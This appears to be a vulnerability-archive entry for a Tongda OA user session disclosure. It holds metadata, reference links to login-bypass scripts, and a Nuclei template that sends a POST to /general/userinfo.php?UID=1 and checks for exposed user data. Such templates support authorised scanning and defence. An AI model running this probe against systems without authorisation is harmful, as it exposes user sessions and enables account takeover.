---
title: 'tongda-session-disclosure: Tongda User Session Disclosure'
cve: ''
severity: 中危
type: ''
vendor: 通达
product: Tongda
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-session-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/w8vSIVexBhJ2HZ0GASXrAU6pmUsK6oRn4bk_lczeHPyCnJwcILhbKS8o6HdZpywV8cwX0_gTMJVJkJGQ1U2YZOBJ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-session-disclosure.yaml
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
- https://blog.csdn.net/weixin_42918771/article/details/105823251
- https://blog.csdn.net/yiiiing/article/details/114397925
- https://github.com/NS-Sp4ce/TongDaOA-Fake-User
- https://cve.imfht.com/poc_detail/7b1e2f2719a305240f142127fe03e1f1480d10ad?lang=en
- https://y4er.com/posts/tongda-fake-user/
- https://zhuanlan.zhihu.com/p/136553411
- https://github.com/advisories/GHSA-c4cq-2j9h-h83c
---

# tongda-session-disclosure: Tongda User Session Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w8vSIVexBhJ2HZ0GASXrAU6pmUsK6oRn4bk_lczeHPyCnJwcILhbKS8o6HdZpywV8cwX0_gTMJVJkJGQ1U2YZOBJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Tongda
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tongda User session exposed.

## PoC

```yaml
id: tongda-session-disclosure

info:
  name: Tongda User Session Disclosure
  author: ritikchaddha
  severity: medium
  description: Tongda User session exposed.
  reference:
    - https://mp.weixin.qq.com/s/llyGEBRo0t-C7xOLMDYfFQ
  metadata:
    max-request: 1
  tags: tongda,disclosure,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/general/userinfo.php?UID=1"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"dept_name":"'
          - '"online_flag":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402206f3b293b3e19f939abfb3f7caffe5fbb3b844378ea984dd415ba173c70e10c1c0220622f916a63d89b98162692fa4c83faf991139a4a25caa6f3976693a695f16c03:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-session-disclosure-tongda-user-session-disclosure.yaml`](../../pocs/2025/2025_tongda-session-disclosure-tongda-user-session-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-session-disclosure.yaml
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
- https://blog.csdn.net/weixin_42918771/article/details/105823251
- https://blog.csdn.net/yiiiing/article/details/114397925
- https://github.com/NS-Sp4ce/TongDaOA-Fake-User
- https://cve.imfht.com/poc_detail/7b1e2f2719a305240f142127fe03e1f1480d10ad?lang=en
- https://y4er.com/posts/tongda-fake-user/
- https://zhuanlan.zhihu.com/p/136553411
- https://github.com/advisories/GHSA-c4cq-2j9h-h83c
